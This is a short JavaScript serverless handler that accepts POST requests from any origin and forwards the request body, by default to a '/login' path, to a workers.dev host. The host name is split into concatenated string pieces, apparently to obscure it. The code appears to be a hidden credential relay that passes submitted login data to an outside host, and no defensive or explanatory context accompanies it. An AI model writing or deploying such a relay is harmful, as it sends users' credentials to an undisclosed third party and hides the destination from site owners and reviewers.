export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(204).end();

  const ep = req.query.ep || '/login';
  const target = 'https://wimter-auth' + '.vdebil1337' + '.workers.dev' + ep;

  const r = await fetch(target, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(req.body || {})
  });
  const data = await r.text();
  res.status(r.status).send(data);
}
